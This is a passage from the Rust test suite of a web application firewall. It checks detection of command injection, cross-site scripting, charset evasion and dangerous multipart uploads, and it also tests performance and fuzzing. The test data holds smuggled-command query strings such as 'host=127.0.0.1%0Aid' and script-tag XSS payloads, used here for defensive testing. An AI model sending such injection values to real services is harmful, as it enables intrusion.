                "x"
            )) >= 5
        );
        assert!(mp("no parts here".into()) >= 5);
        assert!(body(&w, "multipart/form-data", b"--b") >= 5);
        assert_eq!(body(&w, "multipart/form-data", b"\x0a\x01plain"), 0);
        assert!(body(&w, "multipart/form-data", evil.as_bytes()) >= 5);
        assert_eq!(body(&w, "text/plain; charset=gzip+enc", b"x"), 0);
        assert!(body(&w, "text/plain; charset=\"IBM037\"", b"x") >= 5);
    }

    #[test]
    fn a_command_on_a_line_of_its_own() {
        let w = waf("");
        for q in [
            "host=127.0.0.1%0Aid",
            "host=%0Acat+/tmp/x",
            "f=a.txt%0d%0als+-la",
        ] {
            assert!(query(&w, q) >= 5, "missed {q}");
        }
        for q in [
            "t=To+install:%0Acurl+https://example.com/x",
            "t=My+two+pets%0Acat+and+dog",
            "t=milk%0Aeggs%0Abread",
            "t=1%0A2%0A3",
        ] {
            assert!(query(&w, q) < 5, "false positive {q}");
        }
    }

    #[tokio::test]
    async fn json_that_says_it_is_binary() {
        let ask = async |frames: &[&'static [u8]], max| {
            let f: Vec<Result<_, crate::http::BoxError>> = frames
                .iter()
                .map(|d| Ok(http_body::Frame::data(Bytes::from_static(d))))
                .collect();
            let body = http_body_util::StreamBody::new(futures_util::stream::iter(f));
            let h = HeaderMap::new();
            let (is, body) = json_inside(&h, body.boxed_unsync(), max).await.unwrap();
            let all = body.collect().await.unwrap().to_bytes();
            assert_eq!(all, frames.concat(), "the body changed");
            is
        };
        assert!(ask(&[b" {", b"\n", b"\"a\":1}"], 100).await);
        assert!(ask(&[b"[1,2]"], 100).await);
        assert!(ask(&[b"          ", b"     {\"a\":1}"], 8).await);
        for other in [
            &b"\x89PNG\r\n"[..],
            b"%PDF-1.7",
            b"{\\rtf1 x}",
            b"PK\x03\x04",
            b"",
            b"{",
        ] {
            assert!(!ask(&[other], 100).await, "{other:?}");
        }
    }

    #[test]
    fn exclusions() {
        assert!(query(&waf("exclude xss"), "q=%3Cscript%3E") < 5);
        assert!(query(&waf("exclude 2001"), "q=%3Cscript%3E") < 5);
        assert!(query(&waf("exclude sqli"), "q=%3Cscript%3E") >= 5);
    }

    #[test]
    fn exclusions_may_overlap() {
        for opts in ["exclude xss 2001", "exclude 2001 xss"] {
            waf(opts);
        }
    }

    #[test]
    fn openers_without_an_end_stay_cheap() {
        let w = waf("");
        let t = std::time::Instant::now();
        body(&w, "text/plain", &b"/*a".repeat(300_000));
        let part = b"\r\nContent-Disposition: form-data; name=a\r\n\r\n--X";
        let b = [b"--X".to_vec(), part.repeat(15_000)].concat();
        body(&w, "multipart/form-data; boundary=X", &b);
        // quadratic work took minutes here
        assert!(t.elapsed().as_secs() < 10, "{:?}", t.elapsed());
    }

    #[test]
    fn long_uploads_are_followed() {
        let field = |n: &str, v: &str| {
            format!("--X\r\nContent-Disposition: form-data; name=\"{n}\"\r\n\r\n{v}\r\n")
        };
        let file = |n: &str, v: &str| {
            format!(
                "--X\r\nContent-Disposition: form-data; name=\"f\"; filename=\"{n}\"\r\n\r\n{v}\r\n"
            )
        };
        let big = "z\r\n--".repeat(4000);
        let cases = [
            (
                file("a.jpg", &big) + &field("b", "hello") + "--X--\r\n",
                At::Done,
            ),
            (field("a", "") + &file("a.jpg", &big), At::File),
            (
                file("a.jpg", &big) + &field("b", "<script>alert(1)</script>") + "--X--",
                At::Refused,
            ),
            (file("a.jpg", &big) + &file("a.php", "x"), At::Refused),
            (field("a", &big), At::Refused),
            ("--Y\r\n".into(), At::Refused),
        ];
        let w = waf("max_body 4KB");
        let (parts, _) = http::Request::new(()).into_parts();
        let ctx = Ctx::new(
            ([127, 0, 0, 1], 1).into(),
            ([127, 0, 0, 1], 2).into(),
            false,
            "/".parse().unwrap(),
        );
        for (b, want) in cases {
            for step in [1, 7, 1000, b.len()] {
                let mut f = Follow::new(&w, b"X", Hits::default(), &parts, &ctx);
                for c in b.as_bytes().chunks(step) {
                    f.feed(c);
                    assert!(f.buf.len() <= PART_HEAD + 1000 + step);
                }
                assert_eq!(f.state, want, "step {step}: {}", &b[..60.min(b.len())]);
            }
        }
    }

    #[test]
    fn random_input_never_panics() {
        let w = waf("");
        let bits: [&[u8]; 14] = [
            b"%",
            b"&#",
            b"\\u",
            b"/*",
            b"*/",
            b"\xef\xbc",
            b"--b",
            b"\r\n",
            b"\"",
            b";",
            b"{",
            b"name=",
            b"Content-Disposition: form-data",
            b"\0",
        ];
        for seed in 0..3000 {
            let mut rng = fastrand::Rng::with_seed(seed);
            let mut v = Vec::new();
            for _ in 0..rng.usize(..40) {
                if rng.bool() {
                    v.extend_from_slice(bits[rng.usize(..bits.len())]);
                } else {
                    v.push(rng.u8(..));
                }
            }
            for ct in [
                "application/json",
                "application/x-www-form-urlencoded",
                "multipart/form-data; boundary=b",
                "text/xml",
            ] {
                body(&w, ct, &v);
            }
            let mut h = Hits::default();
            w.head(&v, &v, [(&b"cookie"[..], &v[..])].into_iter(), &mut h);
        }
    }
}
